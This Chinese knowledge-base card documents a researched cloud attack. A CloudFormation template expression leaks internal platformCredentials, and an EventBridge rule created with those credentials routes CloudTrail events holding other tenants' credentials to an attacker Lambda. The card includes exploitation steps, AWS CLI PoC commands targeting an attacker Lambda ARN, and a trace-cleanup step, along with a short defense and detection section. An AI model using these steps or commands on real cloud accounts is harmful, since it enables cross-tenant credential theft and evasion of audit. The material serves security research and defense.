---
id: cloud-cloud-iam-cloudformation-lambda-expression-platform-credentials-eventbridge-rule-credential-theft
title: CloudFormation 模板 Lambda 表达式在服务内部环境执行并泄露 platformCredentials：借 EventBridge PutRule/PutTarget 新建 CloudTrail 事件规则，把其它租户凭据送进攻击者 Lambda
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: cloudformation-lambda-expression-platform-credentials-eventbridge-theft
tags:
- aws
- cloudformation
- lambda
- eventbridge
- cloudtrail
- iam
- cloud-service-account
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1100
  verified_at: '2026-12-13T01:46:55+08:00'
  notes: 已对照原文3.1.3节Cataclysms段与图12核对：模板Lambda表达式打印输入得四类凭据之一platformCredentials、其EventBridge权限PutRule/PutTarget/RemoveTarget/DeleteRule、直接PutTarget受TargetArn限制失败、改用PutRule新建AWS API Call via CloudTrail事件规则指向攻击者Lambda并从CloudTrail事件中取得多个普通租户凭据，均一致
url: /docs/cloud/cloud-iam/cloud-cloud-iam-cloudformation-lambda-expression-platform-credentials-eventbridge-rule-credential-theft/
draft: false
kb_aliases:
- Cataclysms in the Cloud Formations
- platformCredentials 泄露
- 云服务内部账号 EventBridge 滥用
- CloudTrail 事件窃取租户凭据
- PutRule 跨租户事件投递
---

## 一句话结论

CloudFormation 支持在模板中使用 Lambda 表达式定义资源，这类表达式在**云服务内部环境**执行而非租户环境。攻击者在模板表达式里把收到的全部输入打印出来，发现四类凭据，其中 `platformCredentials` 属于 CloudFormation 服务内部账号；该内部账号拥有 EventBridge 的 `events:PutRule/PutTarget/RemoveTarget/DeleteRule` 权限。直接 `PutTarget` 指向攻击者 Lambda 因 `events:TargetArn` 限定而失败，但攻击者可以 `PutRule` **新建**一条事件规则，目标设为自己的 Lambda、事件模式选 `AWS API Call via CloudTrail`；规则生效后，攻击者 Lambda 开始收到内部账号的 CloudTrail 审计事件，事件输入中夹带多个普通租户的凭据（如临时 AK/SK），完成跨租户凭据窃取。

## 原理

- **模板 Lambda 表达式的执行环境**：CloudFormation 在处理 `Fn::Transform`/模板内 Lambda 表达式时，由云服务在自己的执行环境中调用处理函数；函数输入里除模板数据外还带多组凭据（含平台内部凭据），这是泄露源。
- **platformCredentials 的权限**：内部账号凭据经枚举发现拥有 EventBridge 规则管理权限（PutRule/PutTarget/RemoveTarget/DeleteRule）。
- **为什么直接 PutTarget 不行**：既有规则的 `TargetArn` 只能指向 CloudFormation 内部账号自己的 Lambda 实例（该规则本就是内部账号触发自身函数用的），把目标改成攻击者 Lambda 会被 IAM/规则约束拒绝。
- **PutRule 新建规则绕过**：`PutRule` 允许创建**新**规则，攻击者把新规则的事件模式设为 `AWS API Call via CloudTrail`、目标设为攻击者账号的 Lambda；由于规则以内部账号身份创建，它能匹配到内部账号可见的 CloudTrail 事件——而 CloudFormation 内部账号开通了 CloudTrail 审计，这些事件中夹带普通租户操作的凭据（请求被审计记录时附带的临时 AK/SK 等）。
- **因果链**：模板表达式泄露内部凭据 → 内部凭据新建事件规则 → 规则把内部账号的审计事件投递给攻击者 Lambda → 从事件输入提取其它租户凭据 → 以租户凭据操作其云资源。

## 触发条件

- 目标云 CloudFormation 支持模板内 Lambda 表达式（`Fn::Transform` 或等效机制），且执行环境会向函数传入平台凭据集合。
- 对应的平台内部账号具备 EventBridge 规则管理权限，且新建规则不限制目标为同账号。
- 内部账号开通了 CloudTrail 审计，且事件负载携带租户凭据（CloudTrail 记录 API 请求签名上下文）。
- 攻击者可部署模板并接收自己 Lambda 的调用。

## 利用步骤

1. 编写 CloudFormation 模板，在 Lambda 表达式/宏处理函数中把 `event` 全部输入序列化打印（或写回模板输出/错误），定位凭据字段。
2. 提取 `platformCredentials`（内部账号 AK/SK/Token），枚举权限确认 EventBridge 规则管理能力。
3. 直接 `PutTarget` 指向自己的 Lambda 验证失败（TargetArn 受限），改用 `PutRule` 新建规则：`EventPattern` 为 `{"source":["aws.cloudtrail"],"detail-type":["AWS API Call via CloudTrail"]}`，`Targets` 指向攻击者账号的 Lambda ARN。
4. 等待事件触发；在攻击者 Lambda 中打印并提取事件中的租户凭据（AK/SK/Token 等）。
5. 以窃得的租户凭据访问对应租户资源，评估影响；清理新建的 EventBridge 规则（RemoveTarget/DeleteRule）降低痕迹。

## PoC

```text
# 模板片段：在 Lambda 表达式中回显输入（伪代码）
Transform: "MyMacro"
# 宏处理函数中：
#   return {"requestId": event["requestId"], "fragment": {"Resources": {}},
#           "echo": json.dumps(event)}   # 观察输出中的 platformCredentials 等
```

```text
# 用 platformCredentials 新建事件规则（AWS CLI 语义）
aws events put-rule --name steal-rule \
  --event-pattern '{"source":["aws.cloudtrail"],"detail-type":["AWS API Call via CloudTrail"]}' \
  --state ENABLED
aws events put-targets --rule steal-rule \
  --targets 'Id=1,Arn=arn:aws:lambda:<region>:<attacker>:function:collect'
```

## 变体与关联

- 变体：其它支持“模板内代码在服务环境执行”的服务（IaC 宏、模板转换函数）都可能泄露平台凭据；EventBridge 侧也可用 `PutEvents`/归档等通道变体。
- 关联：同目录 CloudFormation TemplateURL XXE 卡（另一条取得服务内部账号凭据的路径）；云服务内部账号跨租户代入的一般机理。
- 边界：原文为第三方研究摘要（confidence medium）；`platformCredentials` 的权限集合与 CloudTrail 事件载荷格式随服务版本变化，复用时需先做权限枚举。

## 检测与防御

- 云服务侧：模板表达式执行环境不应向租户可控函数暴露平台凭据；内部账号的 EventBridge 权限最小化，`PutRule` 限制目标账号；CloudTrail 事件负载避免携带凭据。
- 租户侧：关注 CloudFormation 模板中的 Lambda/宏表达式来源与审计输出；避免把敏感凭据传给模板函数。
- 检测：内部账号创建指向外部账号 Lambda 的 EventBridge 规则；CloudTrail 中异常的 PutRule/PutTarget 调用；Lambda 接收 `aws.cloudtrail` 事件的可疑目标。
